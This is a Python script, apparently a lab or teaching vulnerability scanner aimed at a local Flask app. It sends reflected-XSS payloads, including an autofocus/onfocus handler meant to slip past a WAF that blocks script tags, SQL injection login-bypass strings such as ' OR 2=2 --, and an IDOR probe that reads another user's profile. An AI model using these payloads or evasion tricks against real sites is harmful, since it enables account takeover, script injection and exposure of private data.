import requests
import re
from urllib.parse import urljoin
import sys

TARGET_URL = "http://127.0.0.1:5000"

print(f"[*] Starting Custom Vulnerability Scanner for {TARGET_URL}")
print("[*] Target is protected by WAF. Initiating advanced payload evasion...\n")

# Session to persist cookies
session = requests.Session()

def scan_xss():
    print("[+] Scanning for Cross-Site Scripting (XSS)...")
    search_url = urljoin(TARGET_URL, "/search")
    
    # Payload 1: Basic payload (Should be blocked by WAF)
    basic_payload = "<script>alert('xss')</script>"
    
    # Payload 2: WAF Evasion Payload (HTML5 autofocus event handler)
    # The WAF only blocks "<script>", so this will bypass it
    evasion_payload = "<input autofocus onfocus=alert('WAF_Bypassed_XSS')>"
    
    # Test 1
    resp = session.get(search_url, params={'q': basic_payload})
    if resp.status_code == 403:
        print(f"    [-] Basic XSS blocked by WAF: {basic_payload}")
    
    # Test 2
    resp = session.get(search_url, params={'q': evasion_payload})
    if evasion_payload in resp.text:
        print(f"    [!] VULNERABILITY FOUND: Reflected XSS bypassed WAF using payload: {evasion_payload}")
    else:
        print("    [-] XSS Evasion failed.")
    print("")

def scan_sqli():
    print("[+] Scanning for SQL Injection (SQLi)...")
    login_url = urljoin(TARGET_URL, "/login")
    
    # Payload 1: Basic payload (Should be blocked by WAF because of 'OR 1=1')
    basic_payload = "' OR 1=1 --"
    
    # Payload 2: WAF Evasion Payload (Using mathematical equivalence instead of 1=1)
    evasion_payload = "' OR 2=2 --"
    
    # Test 1
    resp = session.post(login_url, data={'username': basic_payload, 'password': 'foo'})
    if resp.status_code == 403:
        print(f"    [-] Basic SQLi blocked by WAF: {basic_payload}")
        
    # Test 2
    resp = session.post(login_url, data={'username': evasion_payload, 'password': 'foo'})
    
    # If successful, we should be redirected or see the dashboard
    if "Admin Dashboard" in resp.text or resp.url.endswith('/dashboard'):
        print(f"    [!] VULNERABILITY FOUND: SQL Injection bypassed WAF using payload: {evasion_payload}")
    else:
        print("    [-] SQLi Evasion failed.")
    print("")

def scan_idor():
    print("[+] Scanning for Insecure Direct Object Reference (IDOR)...")
    profile_url = urljoin(TARGET_URL, "/profile")
    
    # Try accessing another user's profile (user ID 2)
    resp = session.get(profile_url, params={'id': '2'})
    
    if "Johns personal phone number" in resp.text:
        print(f"    [!] VULNERABILITY FOUND: IDOR on /profile endpoint. Successfully accessed User ID 2's private data!")
    else:
        print("    [-] IDOR not found.")
    print("")

if __name__ == "__main__":
    try:
        # Check if server is up
        session.get(TARGET_URL)
        
        scan_xss()
        scan_sqli()
        scan_idor()
        
        print("[*] Scan complete.")
    except requests.exceptions.ConnectionError:
        print(f"[!] Error: Could not connect to {TARGET_URL}. Ensure the Flask app is running.")
        sys.exit(1)
